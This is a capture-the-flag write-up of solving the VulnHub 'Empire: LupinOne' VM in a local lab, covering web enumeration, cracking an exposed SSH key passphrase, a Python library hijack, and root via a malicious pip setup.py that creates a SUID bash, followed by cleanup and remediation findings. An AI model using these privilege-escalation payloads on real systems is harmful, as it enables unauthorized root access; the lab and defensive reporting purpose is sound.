# Empire: LupinOne (VulnHub) — Solved

- Target: `http://127.0.0.1:18080` and `127.0.0.1:12222` (SSH) from WSL2 Kali via reverse tunnel → Windows host NAT forwards `8080→80`, `2222→22` (VirtualBox VM `vm`; bridged Wi-Fi gave no DHCP lease)
- Date: 2026-12-25
- Result: **root** (`uid=1001(icex64) … euid=0(root)` via SUID bash)

## Flags

| File | Content |
|---|---|
| `/home/icex64/user.txt` | `3mp!r3{I_See_That_You_Manage_To_Get_My_Bunny}` (ASCII art + flag, 2,801 bytes) |
| `/root/root.txt` | `3mp!r3{congratulations_you_manage_to_pwn_the_lupin1_box}` + `See you on the next heist.` (ASCII art + flag, 3,325 bytes) |

## Credentials recovered

```
icex64 SSH key passphrase : P@55w0rd!          (from /usr/share/set/src/fasttrack/wordlist.txt)
icex64 key fingerprint    : 4096 SHA256:MBDkb47x64c8nQXqLxInBusjc1MywIWQOewYVFW3DkU
arsene password           : rQ8EE"UK,eV)weg~*nd-`5:{*"j7*Q   (plaintext in /home/arsene/.secret)
webbrowser.py (original)  : sha256 5b27ab423b9629cbba09656527cebe0a3dd92b39003de015d7e215f144e4d3c0
```

## Attack path

1. **Recon & lab networking**
   - Bridged networking on the host's MediaTek Wi-Fi 6E gave the VM no usable address, so the running VM was switched to NAT with persisted forwards:
     ```powershell
     VBoxManage controlvm "vm" nic1 nat
     VBoxManage controlvm "vm" natpf1 "http,tcp,0.0.0.0,8080,,80"
     VBoxManage controlvm "vm" natpf1 "ssh,tcp,0.0.0.0,2222,,22"
     ```
   - WSL2 could not reach the Windows forwarded ports (host firewall, no admin), so WSL runs `sshd` on `2200` and the Windows OpenSSH client reverse-forwards WSL ports to the VirtualBox forwards:
     ```powershell
     ssh -N -i $env:TEMP\opencode\lab2_tunnel `
         -R 127.0.0.1:18080:127.0.0.1:8080 -R 127.0.0.1:12222:127.0.0.1:2222 -p 2200 root@127.0.0.1
     ```
     (`tools/setup_wsl_tunnel.sh` prepares WSL sshd and the key.)
   - From WSL: `nmap -sV -p 18080,12222 127.0.0.1` → `Apache httpd 2.4.48 (Debian)` on 18080, `OpenSSH 8.4p1 Debian 5` on 12222.

2. **Web enumeration (`http://127.0.0.1:18080/`)**
   - Homepage is a 333-byte static page (`/image/arsene_lupin.jpg`) with comment `<!-- Its an easy box, dont give up. -->`.
   - `robots.txt` → `Disallow: /~myfiles`; `/~myfiles/` is a decoy (HTTP 200 with fake "Error 404" body). `/manual/` is 200; `/javascript/`, `/server-status`, `/.htaccess`, `/.htpasswd` are 403.
   - `ffuf -u http://127.0.0.1:18080/~FUZZ/ -w /usr/share/dirb/wordlists/common.txt -fc 404` → `/~secret/` (200, 331 bytes). The page names user `icex64`, says a hidden SSH private key is there and that the passphrase can be cracked with "fasttrack".
   - Hint-derived wordlist (`printf 'mysecret\n'`) against `/~secret/.FUZZ.txt` → `/~secret/.mysecret.txt` (200, 4,689 bytes, `text/plain`): one 4,688-character Base58 line.

3. **Key decoding, crack, SSH as icex64**
   - `python3 tools/base58_decode.py mysecret.txt id_icex64` → 3,433 bytes, OpenSSH private key (4096-bit RSA, `aes256-cbc`, bcrypt KDF; append a trailing newline if `ssh-keygen` complains).
   - `ssh2john id_icex64 > hash.txt`; `john --wordlist=/usr/share/set/src/fasttrack/wordlist.txt hash.txt` → `P@55w0rd!` in < 1 s.
   - `ssh-keygen -p -P 'P@55w0rd!' -N '' -f id_icex64_plain` (non-interactive copy); `ssh -i id_icex64_plain -p 12222 icex64@127.0.0.1` works.
   - User flag: `cat /home/icex64/user.txt` → `3mp!r3{I_See_That_You_Manage_To_Get_My_Bunny}`.
   - `sudo -n -l` → `(arsene) NOPASSWD: /usr/bin/python3.9 /home/arsene/heist.py`.

4. **icex64 → arsene (Python library hijack)**
   - `/home/arsene/heist.py` is world-readable: `import webbrowser` then `webbrowser.open("https://empirecybersecurity.co.mz")`; `note.txt` invites `icex64` to review it.
   - `/usr/lib/python3.9/webbrowser.py` is `-rwxrwxrwx root root` → append an import-time payload that runs a command script as `arsene`:
     ```bash
     cp -p /usr/lib/python3.9/webbrowser.py /tmp/webbrowser.py.orig
     cat >> /usr/lib/python3.9/webbrowser.py <<'EOF'
     import os as _lab_os
     _lab_os.umask(0o022)
     _lab_os.system("sh /tmp/arsene_cmd.sh > /tmp/arsene_out.txt 2>&1")
     EOF
     sudo -n -u arsene /usr/bin/python3.9 /home/arsene/heist.py
     ```
   - `/tmp/arsene_out.txt` (owned by arsene) shows `uid=1000(arsene)` and:
     - `sudo -n -l` → `(root) NOPASSWD: /usr/bin/pip`
     - `cat /home/arsene/.secret` → ``I dont like to forget my password "rQ8EE"UK,eV)weg~*nd-`5:{*"j7*Q"``
   - Restore `cat /tmp/webbrowser.py.orig > /usr/lib/python3.9/webbrowser.py` and verify the SHA-256 above before continuing.

5. **arsene → root (sudo pip)**
   - `/tmp/pip_pkg/setup.py`:
     ```python
     from setuptools import setup
     import os
     os.system(
         "cp /bin/bash /tmp/rootbash; chmod 4755 /tmp/rootbash; "
         "cp /root/root.txt /tmp/rootflag.txt 2>/dev/null; chmod 644 /tmp/rootflag.txt 2>/dev/null"
     )
     setup(name="lupin-pwn", version="0.0.1")
     ```
   - Re-apply the `webbrowser.py` payload (backup `/tmp/webbrowser.py.orig2`) so `/tmp/arsene_cmd.sh` runs `sudo -n /usr/bin/pip install --no-cache-dir /tmp/pip_pkg` as `arsene`; the package builds and installs as root.
   - Restore `webbrowser.py` from `.orig2` and verify SHA-256 again.
   - `/tmp/rootbash -p -c 'id; cat /root/root.txt | tail -n 2'` →
     `uid=1001(icex64) gid=1001(icex64) euid=0(root) groups=1001(icex64)`
     `3mp!r3{congratulations_you_manage_to_pwn_the_lupin1_box}` / `See you on the next heist.`

6. **Evidence & cleanup**
   - Flags, transcripts, HTTP captures, ffuf JSON and john output saved under `artifacts/` (`user.txt`, `root.txt`, `arsene_secret.txt`, `mysecret.txt`, `hash.txt`, `evidence/*`).
   - Cleanup as root: `pip uninstall -y lupin-pwn`; remove `/tmp/rootbash`, `/tmp/rootflag.txt`, `/tmp/pip_pkg`, `/tmp/arsene_cmd.sh`, `/tmp/arsene_out.txt`, `/tmp/arsene_pip_out.txt`, `/tmp/webbrowser.py.orig*`.
   - Post-cleanup checks: `webbrowser.py` SHA-256 matches the original; `pip list | grep -i lupin` empty; `ls -la /root/root.txt` → Permission denied as `icex64`; no `/tmp` tester leftovers.

## Notes / cleanup

- The VM `vm` is left **running and clean** (malicious package uninstalled, SUID bash and temp files removed, `webbrowser.py` restored). It is still on NAT with forwards `0.0.0.0:8080→80` and `0.0.0.0:2222→22`. Take a VirtualBox snapshot now (or revert to a clean one) **before** practising the exploit again.
- Original box weakness `webbrowser.py` mode `0777` is left as shipped (it is part of the challenge).
- Tooling for reproduction is in `tools/`: `setup_wsl_tunnel.sh`, `base58_decode.py`, `decode_and_prep_key.sh`, `crack_key.sh`, `phase1_icex64.sh` … `phase6_cleanup.sh`, plus all report build scripts.
- Full report with PoC, findings, CVSS scoring, remediation and appendices: `Empire_LupinOne_Penetration_Test_Report.docx` and `Empire_LupinOne_Penetration_Test_Report.pdf` (34 pages, PDF page numbers match the DOCX table of contents).

## Root cause & remediation

- **F-01 Critical 9.1 — SSH private key exposed in `/~secret/.mysecret.txt`** (Base58, not encryption) with a weak passphrase present in the public `fasttrack` wordlist → unauthenticated `icex64` SSH access.
  *Fix:* delete `/~secret/` and `.mysecret.txt`, disable `mod_userdir` if unused, rotate the key pair, delete the old public key from `authorized_keys`, and use strong passphrases.
- **F-02 High 7.8 — world-writable `/usr/lib/python3.9/webbrowser.py`** imported by arsene's `sudo`-run `heist.py` → arbitrary code execution as `arsene`.
  *Fix:* restore `root:root` and `0644/0755` on the whole Python library tree; audit for world-writable files (`find / -xdev -type f -perm -0002`); add file-integrity monitoring.
- **F-03 High 7.8 — `(root) NOPASSWD: /usr/bin/pip`** for `arsene` → root via malicious `setup.py`.
  *Fix:* remove the `arsene-pip` sudoers rule; never grant sudo on interpreters or package managers; audit sudoers for `NOPASSWD` and SUID files in `/tmp`.
- **F-04 Medium 5.5 — plaintext password in world-readable `/home/arsene/.secret`** (same password reused).
  *Fix:* delete the file, rotate the password, move secrets to a vault, set home directories to `0700`.
- **F-05 Medium (not scored) — end-of-life platform:** Debian 11 (LTS ended 31 Aug 2026) and Python 3.9 / pip 20.3.4 (EOL 31 Oct 2025).
  *Fix:* migrate to a supported Debian release, patch the kernel/packages and remove the obsolete Python/pip stack.
- Additional hardening observations (O-01…O-04 in the report): `robots.txt` advertises `/~myfiles`; Apache `mod_userdir`, `/manual/`; world-readable `/home/arsene` notes and script; exposed key copy in `/home/icex64/.ssh/id_rsa-aes256-cbc`; set `Options -Indexes`, remove hints and restrict server documentation.
